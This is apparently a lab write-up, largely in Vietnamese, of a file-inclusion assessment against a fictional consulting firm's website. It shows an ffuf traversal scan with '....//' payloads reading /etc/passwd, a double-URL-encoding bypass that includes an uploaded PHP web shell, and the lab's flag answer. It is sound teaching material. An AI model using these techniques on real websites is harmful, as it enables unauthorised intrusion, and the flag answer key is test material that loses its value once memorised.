

Cheatsheet dễ quan sát:
![[File Inclusion - cheatsheet.pdf]]





## Scenario

You have been contracted by `Sumace Consulting Gmbh` to carry out a web application penetration test against their main website. During the kickoff meeting, the CISO mentioned that last year's penetration test resulted in zero findings, however they have added a job application form since then, and so it may be a point of interest.

![Sumace logo, Trusted IT consultants since 1998, services: Identity Access Management, Penetration Testing, ISO27001 Compliance. 'We can do it.' Contact Us button.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/23/sa/1.png)



### Tạo shell.php và đăng nó lên thông qua apply.php


![[Pasted image 20270102161359.png]]


Khi gửi request thì không có gì chặn cả, file gửi lên thành công

![[Pasted image 20270102161518.png]]


từ đó tôi phát hiện ra thêm /thanks.php?n=... khi thử LFI thì đây chỉ là rabbit hole



### trong lúc loay hoay thì /api/image.php?p= có dấu hiệu đáng ngờ nhất

![[Pasted image 20270102161734.png]]


như vậy chúng ta có đầu endpoint chứa khả năng LFI cao
![[Pasted image 20270102161836.png]]


Thực hiện scan LFI bằng ffuf ta được như sau

```bash
ffuf -w /opt/useful/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://154.57.164.81:39266/api/image.php?p=FUZZ' -fs 0
```

```

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://154.57.164.81:39266/api/image.php?p=FUZZ
 :: Wordlist         : FUZZ: /opt/useful/seclists/Fuzzing/LFI/LFI-Jhaddix.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 0
________________________________________________

....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 155ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 157ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 157ms]
....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 157ms]
....//....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 156ms]
....//....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 157ms]
....//....//....//....//etc/passwd [Status: 200, Size: 1041, Words: 7, Lines: 22, Duration: 158ms]
:: Progress: [930/930] :: Job [1/1] :: 257 req/sec :: Duration: [0:00:03] :: Errors: 0 ::

```


Vậy là có lỗ hổng LFI



![[Pasted image 20270102162435.png]]

### tiến hành đọc các file php trên trang này bằng base64 filter


![[Pasted image 20270102163104.png]]

code contact.php

```php
$region = "AT";
$danger = false;

if (isset($_GET["region"])) {
    if (str_contains($_GET["region"], ".") || str_contains($_GET["region"], "/")) {
        echo "'region' parameter contains invalid character(s)";
        $danger = true;
    } else {
        $region = urldecode($_GET["region"]);
    }
}

if (!$danger) {
    include "./regions/" . $region . ".php";
}
```

có vẻ như có code /contact.php?region=... nó kiểm tra xem parameter có dấu . và / không. Cái này có thể bypass bằng url encoding

apply.php cho ta biết trang này sẽ gửi file thông qua api /api/application.php bằng cách gửi POST request

```html
<!DOCTYPE html>
<html>
<head>
    <title>&lt;sumace/></title>

    <link rel="stylesheet"
          href="https://unpkg.com/mvp.css">

    <link rel="stylesheet"
          href="/css/custom.css">
</head>

<body>
    <header>
        <nav>
            <a href="/">
                <img src="/api/image.php?p=a4cbc9532b6364a008e2ac58347e3e3c"
                     height="30"/>
            </a>

            <ul>
                <li><a href="/">Home</a></li>
                <li><a href="/contact.php">Contact</a></li>
                <li>Apply</li>
            </ul>
        </nav>

        <section>
            <header>
                <h1>Work with us.</h1>
                <p>
                    Do you have what it takes?
                    <mark>Let's get it done together</mark>.
                </p>
            </header>

            <form action="/api/application.php"
                  method="POST"
                  enctype="multipart/form-data">

                <p>
                    Fill out this form, and we will contact you
                    if we think you are a good fit.
                </p>

                <label>First Name*</label>
                <input type="text" name="firstName" required />

                <label>Last Name*</label>
                <input type="text" name="lastName" required />

                <label>Email*</label>
                <input type="email" name="email" required />

                <label>Resume (.docx, .pdf)*</label>
                <input type="file" name="file" required />

                <label>Any additional notes</label>
                <textarea name="notes"></textarea>

                <input type="submit" value="Upload" />

            </form>
        </section>
    </header>

    <footer>
        <hr>

        <p>
            <a href="/">
                <img src="/api/image.php?p=a4cbc9532b6364a008e2ac58347e3e3c"
                     height="25"/>
            </a>
            <br>

            Sumace Consulting Gmbh<br>
            Rasumofskygasse 23/25, 1030 Wien<br>
            +43 670 8872 958<br>
        </p>
    </footer>
</body>
</html>
```


application.php

```php
<?php

$firstName = $_POST["firstName"];
$lastName = $_POST["lastName"];
$email = $_POST["email"];

$notes = (isset($_POST["notes"]))
    ? $_POST["notes"]
    : null;

$tmp_name = $_FILES["file"]["tmp_name"];
$file_name = $_FILES["file"]["name"];

$ext = end((explode(".", $file_name)));

$target_file = "../uploads/"
    . md5_file($tmp_name)
    . "."
    . $ext;

move_uploaded_file($tmp_name, $target_file);

header("Location: /thanks.php?n=" . urlencode($firstName));

?>
```


như vậy ta có thể hiểu rằng như sau:

Sau khi đăng file lên thông qua form của apply.php, code sẽ gọi api application.php để làm nhiệm vụ như sau
- mã hóa tên file bằng md5
- lưu code ở phần /uploads
- Chúng ta có thể thực thi code này bằng cách dùng /contact.php để gọi file này nhưng phải url encode để filter bypass nó

	

ta md5sum cái tên file shell.php và url encode nó và interact với /contact.php

![[Pasted image 20270102165115.png]]

well nó vẫn chưa bypass được với lý do là browser cũng thực hiện decode nữa nên là ta url encode 2 lần thì nó sẽ ra được

như vậy tôi đã tiêm được file vào vào có web shell.
![[Pasted image 20270102165716.png]]


Đọc flag
![[Pasted image 20270102165844.png]]
# Tasks

### Task1: Assess the web application and use a variety of techniques to gain remote code execution and find a flag in the / root directory of the file system. Submit the contents of the flag as your answer.



answer: eedbb78d4800aa45573840ed6bd2d1e3